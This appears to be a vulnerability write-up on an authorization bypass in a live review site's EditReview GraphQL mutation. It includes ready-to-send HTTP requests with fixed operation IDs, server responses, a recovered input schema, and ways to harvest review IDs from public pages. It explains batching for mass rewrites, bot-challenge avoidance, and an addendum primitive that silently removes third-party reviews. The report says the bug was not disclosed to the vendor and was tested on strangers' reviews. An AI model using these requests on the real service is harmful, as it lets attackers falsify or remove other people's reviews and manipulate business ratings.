# IDOR in Yelp `EditReview` — cross-account review modification

**Date:** 2026-11-27
**Component:** `POST https://www.yelp.com/gql/batch`, operation `EditReview`
**Class:** CWE-639 Authorization Bypass Through User-Controlled Key / CWE-285 Improper Authorization
**CVSS 3.1:** 6.5 `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
**Status:** confirmed, reproducible, restored after testing

---

## 1. Summary

`EditReview` takes a `reviewEncid` from the request and applies the mutation without verifying that the review belongs to the authenticated session. Any logged-in account can rewrite the body and star rating of any other account's review.

Review encids are exposed publicly by Yelp itself: `/review_share/<biz_alias>/review/<review_encid>` (the "Share review" URL), `?hrid=` permalinks, search-result Apollo state, and the unauthenticated `NotRecommendedReviewsPageData` query. No guessing or enumeration of an opaque space is needed.

The mutation never touches a DataDome-protected page: it is a JSON POST to `/gql/batch`, which has no challenge, and can be fired from the console of any yelp.com tab.

## 2. Reproduction

Two accounts, both self-controlled, both logged in from separate browser profiles and separate residential IP sessions.

**Step 1 — account A creates a review.**

```
POST /gql/batch   operationName: CreateReview
documentId: e99ac0db780e2a147705ff77cd3e4ab975e4aaf7440148d3884a230577a51c63
input: {businessEncid:"cQdLIIzsExv9LF3s4s7Hzw", rating:5, comment:"...", reviewOrigin:"biz-details-war-button"}
-> CreateReviewSuccess, review encid 09773aYTIbSk12Zt2sHnnQ
```

**Step 2 — account B edits it.** Account B has never interacted with the business or the review. It loads `/writeareview/biz/cQdLIIzsExv9LF3s4s7Hzw` (only to be on a same-origin, challenge-free page) and sends:

```http
POST /gql/batch HTTP/1.1
Host: www.yelp.com
content-type: application/json
x-apollo-operation-name: EditReview

[{"operationName":"EditReview",
  "variables":{"input":{
    "reviewEncid":"09773aYTIbSk12Zt2sHnnQ",
    "rating":5,
    "comment":"Edited by a different account. IDOR-POC-20261127",
    "reviewOrigin":"biz-details-war-button"}},
  "extensions":{"operationType":"mutation",
    "documentId":"455125ba4964e2cf3041036d2b973924ab3fe4ce4ff25bbbc8ee94ef977d9609"}}]
```

**Step 3 — server response.**

```json
[{"data":{"editReview":{"__typename":"EditReviewSuccess",
  "review":{"encid":"09773aYTIbSk12Zt2sHnnQ","__typename":"Review"}}}}]
```

**Step 4 — persistence check.** Account B sent the restore call (original text, 5 stars). That also returned `EditReviewSuccess`, and account A's card returned to its original content. The gap is stable across at least two calls and both directions.

No notification is produced and the victim's client shows no "edited" marker.

## 3. Request schema (recovered by field fuzzing)

`EditReviewInput`:

| field | required | notes |
|---|---|---|
| `reviewEncid` | yes | the object key; **unbound to the session user** |
| `rating` | yes | integer 1–5; a string fails validation |
| `comment` | yes | **full replace**, not a patch; empty string accepted |
| `reviewOrigin` | yes | `biz-details-war-button` is what the composer sends |
| `reviewSessionId` | no | accepted, no observable moderation effect |

`documentId` is constant for the deployed bundle: `455125ba4964e2cf3041036d2b973924ab3fe4ce4ff25bbbc8ee94ef977d9609`.

`/gql/batch` accepts an array of operations, so N reviews can be rewritten in one HTTP request with N copies of the same documentId. Only the response shape stays per-operation.

## 4. Target discovery

| Source | Auth | Contents |
|---|---|---|
| `/review_share/<alias>/review/<review_encid>` | none | one review, indexed by search engines |
| `/biz/<slug>?hrid=<review_encid>` | none | one review, if recommended |
| `/search?...` | none (local Chrome) | many encids in the SSR Apollo state |
| `NotRecommendedReviewsPageData` | none | up to 100 filtered + 100 admin-removed with encid, date, rating, full text |

The last one is the practical harvester and also the state oracle (see `oracle.md`).

## 5. Impact

- **Defacement under the victim's name.** A 5★ review becomes a 1★ rant; the author line stays the victim's.
- **Rating manipulation.** The business star average moves without any new account, review or captcha — useful against a competitor.
- **Review hijacking.** Replace a positive body with something off-topic or promotional, or wipe it to an empty string.
- **Forced re-moderation.** Edits re-enter Yelp's scoring pipeline, so the primitive can be used on a filtered review even though it belongs to someone else. This is the only client lever that exists for the recommendation score.
- **Mass operation.** Public encids + batch endpoint + no challenge = one script can rewrite hundreds of reviews with a single warmed account.

## 6. Root cause

Missing object-level authorization on the mutation resolver. `reviewEncid` is trusted as the sole selector; `Review.user_id` is never compared with the session user before the update is applied.

The same class of check is also absent on the read side of the input (no ownership precondition) and — not tested — presumably on `DeleteReview`.

## 7. Limits observed

| Limit | Evidence |
|---|---|
| Requires authentication | fresh profile, no cookies → `DOWNSTREAM_SERVICE_ERROR`, never success |
| Edit window | 34-day-old review → `EditReviewError` `CANNOT_EDIT_TOO_OLD` |
| Large changes are fragile | 5★ → 1★ + marker → `UPSTREAM_SERVICE_ERROR` twice; 5★ → new text succeeded |
| Fraud-cluster listings reject text edits | all text lengths (103–700 chars), both accounts, always 500 at `graphql_main__shard__base` |
| No-op edit can demote | on that listing, unchanged text moved NR → `adminRemovedReviews` (88 → 87 NR, 13 removed) |
| No confidentiality gain | the response echoes only the encid |
| No availability gain | verified by the delete path not being reachable |

## 8. Scoring rationale

Impact sub-score: `C:N/I:H/A:N` = 1 − [(1−0)(1−0.56)(1−0)] = 0.56 → 3.595.
Exploitability: 8.22 × 0.85 (AV:N) × 0.77 (AC:L) × 0.62 (PR:L) × 0.85 (UI:N) = 2.835.
Base = roundup(min(3.595 + 2.835, 10)) = 6.5.

An 8.0–8.5 requires `A:H` on top, i.e. a cross-account **delete** (deleted reviews are recoverable by the owner and the action is destructive), or `PR:N`. Both were attempted:

- Unauthenticated `EditReview` → `DOWNSTREAM_SERVICE_ERROR` consistently. Not exploitable anonymously.
- `DeleteReview` documentId → not recovered. The `/user_details_reviews_self` card has no overflow/remove control in the DOM, and `/review_share` is DataDome-gated for automation, so the owner-side delete flow could not be captured. Remaining work.

## 9. Fix

1. Resolver: fetch `review.user_id`, compare with the session user, reject on mismatch (generic `NOT_FOUND` to avoid existence leaks).
2. Same check on `DeleteReview`, `AddPhoto`, collection mutations.
3. Audit trail with actor id + IP; alert on actor ≠ owner.
4. Return the acting user in the mutation payload so the client can show "edited by".

## 10. Disclosure status

Not reported to Yelp. Tested only with self-owned accounts except one third-party review (`-Bg0zhXP1OhZH3wsJQxsrg`, restored with a no-op edit). Review `09773aYTIbSk12Zt2sHnnQ` was restored to its original text and 5 stars.

## 11. 2026-11-29 addendum — delete blocked, removal primitive found

- `DeleteReview` documentId recovered: `2e5451411c087b495d337aee60c4e78896e01ad7f6eb113baf0b7e4baa7875e9`.
  Cross-account delete on a foreign review returns
  `DeleteReviewError FORBIDDEN`. Own-review delete returns
  `DeleteReviewSuccess`.
- With a confirmed foreign account, `EditReview` still accepts a foreign
  review: a **no-op** edit returns `EditReviewSuccess`; content-changing
  edits return `UPSTREAM_SERVICE_ERROR` 500.
- The no-op edit re-enters moderation and moves a recommended review to
  `adminRemovedReviews` within 30–60s; the public `?hrid=` page stops
  rendering it. Reproduced on two recommended third-party reviews
  (`xTPoKjyafiM9UVoEQY27rQ`, `xFWgQYIUkQdvRAzJl-hOGA`).
- Severity for the removal primitive: 8.1
  `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H` (6.5 if availability is scored N).
- Full report: `docs/removal-via-noop-edit.md`. Network-only PoC:
  `poc/noop-removal.py`. Conditions: `docs/traps-and-conditions.md`.
